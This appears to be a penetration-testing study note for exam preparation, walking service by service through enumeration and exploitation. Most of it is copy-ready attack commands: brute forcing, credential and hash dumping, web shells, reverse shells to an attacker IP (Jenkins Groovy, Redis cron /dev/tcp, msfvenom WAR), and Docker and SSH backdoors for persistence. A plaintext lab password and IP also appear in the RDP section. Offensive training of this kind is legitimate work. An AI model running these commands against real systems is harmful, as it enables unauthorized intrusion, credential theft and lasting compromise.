

---

# Phase 2 – Service Enumeration & Exploitation

> [!ABSTRACT] Goal
> For every live host, identify all open ports, services, versions, and misconfigurations. This phase feeds directly into exploitation — the more thorough, the better.

> [!CAUTION] Rule
> **⚠️ Complete enumeration of ALL hosts before pivoting to exploitation.** Use `-oN`, `-oX`, or `-oA` to save all scan output for your report.

---

## 📋 Overview

Service enumeration is about interacting with open ports to extract maximum information and identify "quick wins." This guide covers the exhaustive methodology for enumerating and exploiting common network services, from standard file shares to modern APIs and databases.

---

## 🔍 Phase 1: Port Scanning Methodology

> [!EXAMPLE] The 4-Step Nmap Methodology
> ```bash
> # STEP 1 – Fast full TCP scan (all 65535 ports) – run this first
> sudo nmap -Pn -p- --min-rate 5000 -oN tcp_all_ports.txt <IP>
> 
> # STEP 2 – Service/version + default scripts on discovered ports only
> sudo nmap -Pn -sC -sV -p <port,list> -oN tcp_services.txt <IP>
> 
> # STEP 3 – UDP scan of top 20 most common UDP ports
> sudo nmap -Pn -sU --top-ports 20 -oN udp_top20.txt <IP>
> 
> # STEP 4 – Aggressive scan (OS detection + traceroute + scripts) – use carefully
> sudo nmap -A -p <ports> -oN aggressive.txt <IP>
> 
> # Automated multi-scan tool
> autorecon <IP>           
> ```

---

## 💥 Phase 2: Service Enumeration & Exploitation

### 📂 1. File Sharing & Transfer Services

#### FTP (Port 21)
```bash
# Check for anonymous login
ftp <IP> # Username: anonymous  Password: anonymous (or blank)

# Nmap scripts
nmap -p 21 --script ftp-anon,ftp-syst,ftp-bounce <IP>

# lftp – capable client with recursive download support
lftp <IP>
lftp> mirror --only-newer --parallel=3 .   # Faster parallel download

# wget recursive FTP download (anonymous)
wget --mirror ftp://anonymous:anonymous@<IP>/

# Check if write access is available
ftp <IP>
> mkdir pentest_write_test
> rmdir pentest_write_test    # If both work – directory is writable!
> passive                     # Toggle if connection hangs (firewall issue)

# Brute force
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://<IP>
medusa -h <IP> -U users.txt -P pass.txt -M ftp

# Metasploit modules
use auxiliary/scanner/ftp/ftp_version     
use auxiliary/scanner/ftp/anonymous       
use auxiliary/scanner/ftp/ftp_login       

# Known CVEs
# vsftpd 2.3.4 backdoor (CVE-2011-2523) – opens shell on port 6200
use exploit/unix/ftp/vsftpd_234_backdoor
# nc -nv <IP> 6200

# ProFTPD 1.3.5 mod_copy RCE (CVE-2015-3306)
use exploit/unix/ftp/proftpd_133c_backdoor
# Manual: SITE CPFR /etc/passwd  →  SITE CPTO /var/www/html/passwd.txt
```
> [!CHECK] Things to look for: Config files, SSH keys, DB dumps, web app source code, writable directories, backdoored versions.

#### SMB (Ports 139 / 445)
```bash
# Check SMB version and signing
nmap -p 139,445 --script smb-security-mode,smb2-security-mode,smb-vuln* <IP>

# List shares (null session) & Authenticated
smbclient -L //<IP>/ -N
smbmap -H <IP>
smbclient -L //<IP>/ -U <user>%<pass>

# Comprehensive enumeration
enum4linux-ng -A <IP> | tee enum4linux.txt

# Check for EternalBlue (MS17-010) & MS08-067
nmap -p 445 --script smb-vuln-ms17-010 <IP>
nmap -p 445 --script smb-vuln-ms08-067 <IP>

# rpcclient – enumerate users and domain info (null session)
rpcclient -U "" -N <IP>
> srvinfo | enumdomusers | enumdomgroups | querydominfo | netshareenum
> queryuser 0x3e8 | querygroupmem 0x200 | getdompwinfo | enumprinters

# netexec (crackmapexec) – Swiss Army Knife
netexec smb <IP> -u '' -p ''                       # Null session
netexec smb <IP> -u 'guest' -p ''                  # Guest
netexec smb <IP> -u <user> -p <pass> --shares --users --groups --pass-pol
netexec smb <IP> -u <user> -p <pass> --sam         # Dump SAM (needs admin)
netexec smb <IP> -u <user> -p <pass> --lsa         # Dump LSA
netexec smb <IP> -u <user> -p <pass> -x 'whoami'   # RCE
netexec smb 192.168.1.0/24 -u <user> -p <pass>     # Spray
netexec smb <IP> -u <user> -p <pass> -M spider_plus -o READ_ONLY=true

# smbmap recursive & file transfer
smbmap -H <IP> -u <user> -p <pass> -R             # Recursive
smbmap -H <IP> -u <user> -p <pass> --download '<share>\file.txt'
smbmap -H <IP> -u <user> -p <pass> --upload '/local/shell.php' '<share>\shell.php'

# GPP (Group Policy Preferences) passwords
smbclient //<IP>/SYSVOL -U <user>%<pass>
> recurse ON
> prompt OFF
> mget *             
grep -ri "cpassword" ./sysvol_dump/
gpp-decrypt <cpassword_value>

# SID enumeration & Relay
impacket-lookupsid <domain>/<user>:<pass>@<IP>     
impacket-lookupsid anonymous@<IP>                   
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
```
> [!CHECK] Things to look for: Null/guest access, writable shares, MS17-010/MS08-067, SMB signing disabled, GPP cpassword, SYSVOL readable.

#### NFS (Ports 111 / 2049) & Rsync (Port 873)
```bash
# NFS
showmount -e <IP>
nmap -p 111,2049 --script nfs-ls,nfs-showmount,nfs-statfs <IP>
sudo mkdir /mnt/nfs
sudo mount -t nfs <IP>:/share /mnt/nfs -o nolock
cat /etc/exports     # Check for no_root_squash

# Rsync
rsync rsync://<IP>/
rsync --list-only rsync://<IP>/<module>/
rsync -av rsync://<IP>/<module>/ ./local_copy/
rsync shell.php rsync://<IP>/<module>/var/www/html/shell.php # Upload if writable
nmap -p 873 --script rsync-list-modules <IP>
rsync -av --password-file=pass.txt rsync://<user>@<IP>/<module>/ ./
```

#### TFTP (Port 69 UDP)
```bash
nmap -sU -p 69 --script tftp-enum <IP>
tftp <IP>
> get <filename>
> put <filename>
```

---

### 🌐 2. Web & Application Servers

#### HTTP/HTTPS (Ports 80 / 443 / 8080 / 8443)
```bash
# Fingerprinting
whatweb http://<IP>
curl -I http://<IP>          

# Directory bruteforcing
gobuster dir -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt,bak -o gobuster.txt
ffuf -u http://<IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -o ffuf.txt
feroxbuster -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt
dirsearch -u http://<IP> -e php,html,js,txt,bak,zip,sql -o dirsearch_out.txt
wfuzz -c -w /usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 http://<IP>/FUZZ

# Virtual hosts
gobuster vhost -u http://<IP> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# Scanners & Spiders
nikto -h http://<IP> -o nikto.txt
gospider -s http://<IP> -o gospider_out/
hakrawler -url http://<IP> -depth 3
eyewitness --web -f urls.txt --no-prompt

# Sensitive files check
curl http://<IP>/.git/HEAD        
curl http://<IP>/.env             
curl http://<IP>/backup.zip       
curl http://<IP>/phpinfo.php      
for f in .env .env.backup config.php.bak wp-config.php.bak web.config.bak; do
  code=$(curl -so /dev/null -w "%{http_code}" http://<IP>/$f)
  [[ $code != 404 ]] && echo "[!] Found: $f (HTTP $code)"
done

# WAFs & Headers
wafw00f http://<IP>
curl -X OPTIONS http://<IP>/ -v
curl -sI http://<IP> | grep -iE 'X-Frame-Options|X-XSS-Protection|Content-Security-Policy'

# git-dumper
git-dumper http://<IP>/.git ./git_dump
```

#### IIS / WebDAV
```bash
nmap -p 80,443 --script http-webdav-scan <IP>
davtest -url http://<IP>/webdav/
cadaver http://<IP>/webdav/

# MOVE method bypass
curl -X PUT http://<IP>/shell.txt --data-binary @shell.aspx -u user:pass
curl -X MOVE --header "Destination:http://<IP>/shell.aspx" http://<IP>/shell.txt -u user:pass

# IIS short filename disclosure
curl "http://<IP>/*~1*/.aspx"           
java -jar iis_shortname_scanner.jar 2 10 http://<IP>/
```

#### Apache Tomcat (8080 / 8009) & Jenkins (8080 / 50000)
```bash
# Tomcat
curl -u admin:admin http://<IP>:8080/manager/html
msfvenom -p java/shell_reverse_tcp LHOST=<ATTACKER-IP> LPORT=4444 -f war -o shell.war
curl -u admin:admin -T shell.war "http://<IP>:8080/manager/text/deploy?path=/shell&update=true"
nmap -p 8009 --script ajp-headers <IP> # Ghostcat CVE-2020-1938
curl -X PUT "http://<IP>:8080/shell.jsp/" -d "<%Runtime.getRuntime().exec(request.getParameter(\"cmd\"));%>" # CVE-2017-12617

# Jenkins
curl -s http://<IP>:8080/api/json?pretty=true         
curl -s http://<IP>:8080/asynchPeople/                
hydra -L users.txt -P rockyou.txt http-form-post "<IP>:8080/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username" -t 10
java -jar jenkins-cli.jar -s http://<IP>:8080 help 2>&1
```
```groovy
// Jenkins Script Console RCE (Linux)
String host="<ATTACKER-IP>"; int port=4444;
String cmd="/bin/bash"; Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port); InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){ while(pi.available()>0)so.write(pi.read()); while(pe.available()>0)so.write(pe.read());
while(si.available()>0)po.write(si.read()); so.flush();po.flush(); Thread.sleep(50); }p.destroy();s.close();

// Jenkins Script Console RCE (Windows)
cmd = "cmd.exe /c whoami"
def proc = cmd.execute()
println proc.text
```

---

### 🗄️ 3. Databases & Caching

#### MSSQL (1433), MySQL (3306), PostgreSQL (5432)
```bash
# MSSQL
mssqlclient.py <DOMAIN>/<user>:<pass>@<IP> -windows-auth
nmap -p 1433 --script ms-sql-info,ms-sql-config,ms-sql-empty-password,ms-sql-ntlm-info <IP>
```
```sql
-- MSSQL RCE
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami'; 
```
```bash
# MySQL
mysql -h <IP> -u root -p
nmap -p 3306 --script mysql-info,mysql-enum,mysql-empty-password,mysql-databases <IP>
```
```sql
-- MySQL File Read/Write
SELECT load_file('/etc/passwd');        
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';  
```
```bash
# PostgreSQL
psql -h <IP> -U postgres
```
```sql
-- PostgreSQL RCE
COPY cmd_exec FROM PROGRAM 'id';   
```

#### Oracle (1521)
```bash
nmap -p 1521 --script oracle-tns-version,oracle-sid-brute <IP>
odat all -s <IP> -p 1521                               
odat sidguesser -s <IP> -p 1521                        
odat passwordguesser -s <IP> -p 1521 -d <SID>         
odat utlfile -s <IP> -p 1521 -U <user> -P <pass> -d <SID> --getFile /etc/passwd /tmp/passwd
sqlplus <user>/<pass>@<IP>:1521/<SID>
```

#### Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200)
```bash
# Redis
redis-cli -h <IP>
redis-cli -h <IP> CONFIG GET *
# SSH Key Injection RCE
ssh-keygen -t rsa -f redis_key -N ""
redis-cli -h <IP> SET ssh_key "\n\n$(cat redis_key.pub)\n\n"
redis-cli -h <IP> CONFIG SET dir /root/.ssh
redis-cli -h <IP> CONFIG SET dbfilename authorized_keys
redis-cli -h <IP> BGSAVE
# Cron RCE
redis-cli -h <IP> SET cron "\n\n* * * * * bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1\n\n"
redis-cli -h <IP> CONFIG SET dir /var/spool/cron/crontabs
redis-cli -h <IP> CONFIG SET dbfilename root
redis-cli -h <IP> BGSAVE

# MongoDB
mongosh --host <IP> --port 27017
> show dbs
> use admin
> db.system.users.find()                   

# Memcached
nc -nv <IP> 11211
> stats
> stats cachedump <slab_id> 100
> get <key>

# Elasticsearch
curl -s http://<IP>:9200/_cat/indices?v               
curl -s http://<IP>:9200/<index_name>/_search?q=password&pretty
```

---

### 🏢 4. Directory, Identity & Remote Access

#### LDAP (389/636) & Kerberos (88) & RPC (135)
```bash
# LDAP
ldapsearch -x -H ldap://<IP> -s base namingcontexts
ldapsearch -x -H ldap://<IP> -b "dc=<domain>,dc=<tld>" "(objectClass=user)" sAMAccountName description | grep -A1 'description' # CRITICAL: Hunt for passwords in descriptions
python3 windapsearch.py --dc-ip <IP> -d <domain> --da   
netexec ldap <IP> -u <user> -p <pass> --users --password-not-required --admin-count --trusted-for-delegation -M laps -M adcs
ntlmrelayx.py -t ldap://<DC-IP> --escalate-user <low-priv-user> # Relay

# Kerberos
kerbrute userenum --dc <IP> -d <domain> users.txt
kerbrute passwordspray --dc <IP> -d <domain> users.txt '<Password123>'
nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='<DOMAIN>' <IP>

# RPC
rpcinfo -p <IP>
rpcclient -U "" -N <IP>
> srvinfo | enumdomusers | enumdomgroups | querydominfo | netshareenum | getdompwinfo
```

#### SSH (22), RDP (3389), WinRM (5985/5986)
```bash
# SSH
ssh -v <IP>
ssh -o "PreferredAuthentications=none" <user>@<IP>
ssh2john id_rsa > id_rsa.hash
john id_rsa.hash --wordlist=rockyou.txt
hashcat -m 22921 id_rsa.hash rockyou.txt
netexec ssh <IP> -u <user> -p <pass> -x "cat /etc/shadow"
echo "ssh-rsa AAAA[your-pub-key]" >> ~/.ssh/authorized_keys # Persistence

# RDP
xfreerdp /v:<IP> /u:<user> /p:<pass> /cert-ignore
# icarus valid xfree command 
xfreerdp3 /u:cybervaca /p:'&aue%C)}6g-d{w' /v:10.129.228.115 /cert:ignore +clipboard /drive:share,/tmp /w:1920 /h:1080 /smart-sizing /floatbar
crowbar -b rdp -s <IP>/32 -u <user> -C rockyou.txt
nmap -p 3389 --script rdp-vuln-ms12-020 <IP> # BlueKeep

# WinRM
curl http://<IP>:5985/wsman
evil-winrm -i <IP> -u <user> -p <pass>
evil-winrm -i <IP> -u <user> -H <NTLM-hash>    
evil-winrm -i <IP> -u <user> -p <pass> -s /path/to/scripts/    
> Invoke-BloodHound -CollectionMethod All   
```

#### SMTP (25), POP3 (110), DNS (53), SNMP (161)
```bash
# SMTP
smtp-user-enum -M VRFY -U users.txt -t <IP>
swaks --to test@<domain> --from attacker@evil.com --server <IP> --auth LOGIN --auth-user admin --auth-password pass
nc -nv <IP> 25 # EHLO -> MAIL FROM -> RCPT TO -> DATA (Open Relay Test)
```
```python
# Python quick relay test
import smtplib
s = smtplib.SMTP('<IP>', 25)
s.sendmail('test@test.com', 'victim@target.com', 'Subject: Test\n\nBody')
s.quit()
```
```bash
# POP3 / IMAP
nc -nv <IP> 110 # USER -> PASS -> LIST -> RETR 1
nc -nv <IP> 143 # a1 LOGIN -> a2 LIST -> a3 SELECT INBOX -> a4 FETCH 1 BODY[]

# DNS
dig axfr @<IP> <domain>
dnsrecon -d <domain> -n <IP> -t axfr
amass enum -active -d <domain> -o amass_active.txt
fierce --domain <domain>
nmap -p 53 --script dns-cache-snoop,dns-recursion <IP>

# SNMP
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <IP>
snmpwalk -v1 -c public <IP> 1.3.6.1.4.1.77.1.2.25   # Windows users
snmpwalk -v1 -c public <IP> 1.3.6.1.2.1.25.4.2.1.2  # Running processes
snmp-check <IP>
```

---

### ⚙️ 5. Infrastructure & Misc Services

#### IPMI (623 UDP), Docker API (2375), VoIP/SIP (5060)
```bash
# IPMI
nmap -sU -p 623 --script ipmi-version,ipmi-cipher-zero <IP>
use auxiliary/scanner/ipmi/ipmi_dumphashes # Metasploit
hashcat -m 7300 ipmi_hashes.txt rockyou.txt
use auxiliary/scanner/ipmi/ipmi_cipher_zero
ipmitool -I lanplus -H <IP> -U admin -P "" -C 0 user set password 2 newpassword
ipmitool -I lanplus -H <IP> -U admin -P <pass> sol activate    

# Docker API
curl http://<IP>:2375/version
docker -H tcp://<IP>:2375 ps -a
# Escape to host
docker -H tcp://<IP>:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh
# Persistent backdoor
docker -H tcp://<IP>:2375 run -v /:/mnt --rm alpine sh -c "echo 'root2::0:0:root:/root:/bin/bash' >> /mnt/etc/passwd"

# VoIP / SIP
svmap <IP>               
svwar -e100-999 <IP>     
svcrack -u 100 -d rockyou.txt <IP>   
nmap -sU -p 5060 --script sip-enum-users,sip-methods <IP>
```

---

## 🧠 Phase 3: Post-Enumeration Triage & Cleanup

### Organizing Loot
```bash
mkdir -p loot/{nmap,shares,web,creds,hashes}
grep -ri "cpassword\|password\|secret" ./sysvol_dump/ ./git_dump/ > loot/creds/juicy.txt
```

### Cleanup
```bash
sudo umount /mnt/nfs
pkill smbclient
pkill rpcclient
```

---

## 🗺️ Exam Mental Model

```text
Service Exploitation Triage
 ├── No Auth / Default Creds ➔ FTP Anon, SMB Null, Redis/Mongo Unauth, Tomcat/Jenkins admin:admin
 ├── Misconfigurations ➔ NFS no_root_squash, WebDAV PUT, SMB Signing Disabled (Relay)
 ├── Info Disclosure ➔ DNS AXFR, LDAP Descriptions, Git/SVN exposed, SNMP 'public'
 └── Known CVEs ➔ MS17-010, vsftpd 2.3.4, Ghostcat, BlueKeep, IPMI Cipher Zero
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection | Mitigation |
|---|---|---|
| **Unauthenticated APIs** | Cleartext DB/Redis/Docker traffic from external IPs. | Enforce auth, bind to `127.0.0.1`, use TLS/mTLS. |
| **SMB/LDAP Relays** | NTLM authentication logs showing unexpected source IPs. | Enforce SMB/LDAP signing, disable NTLMv1, use EPA. |
| **WebDAV / PUT** | IIS/Apache access logs showing PUT/MOVE methods. | Disable WebDAV if not needed, restrict write permissions. |
| **Cleartext Protocols** | PCAP analysis showing FTP, Telnet, SNMPv1/2c, POP3. | Use SFTP, SSH, SNMPv3, IMAPS, POP3S. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Always check for "No Auth" first:** Redis, MongoDB, Docker API, and Elasticsearch are frequently left completely unauthenticated in enterprise environments.
> 2. **LDAP Descriptions are Gold:** Always dump the `description` field in LDAP/AD. Sysadmins notoriously store plaintext passwords there.
> 3. **WebDAV + MOVE = Shell:** If you can upload a `.txt` file via WebDAV but not an `.aspx`/`.php` file, use the `MOVE` method to rename it after upload.
> 4. **Docker API = Root:** An exposed Docker API on port 2375 is an instant win. Just mount the host root filesystem to a container.

---

## 🔗 Related Topics
- [[Initial Enumeration & Scanning]]
- [[Active Directory Enumeration]]
- [[Web Application Attacks]]
- [[Pivoting and Tunneling]]

---

## 🧪 Practice
- [ ] Exploit an unauthenticated Redis instance to write an SSH key and gain root access.
- [ ] Use `ldapsearch` to extract user descriptions and find plaintext passwords.
- [ ] Bypass WebDAV extension filtering using the `curl -X MOVE` technique.
- [ ] Mount an NFS share with `no_root_squash` and execute a SUID binary to get root.
- [ ] Dump GPP `cpassword` from SYSVOL via an SMB null session and decrypt it.
```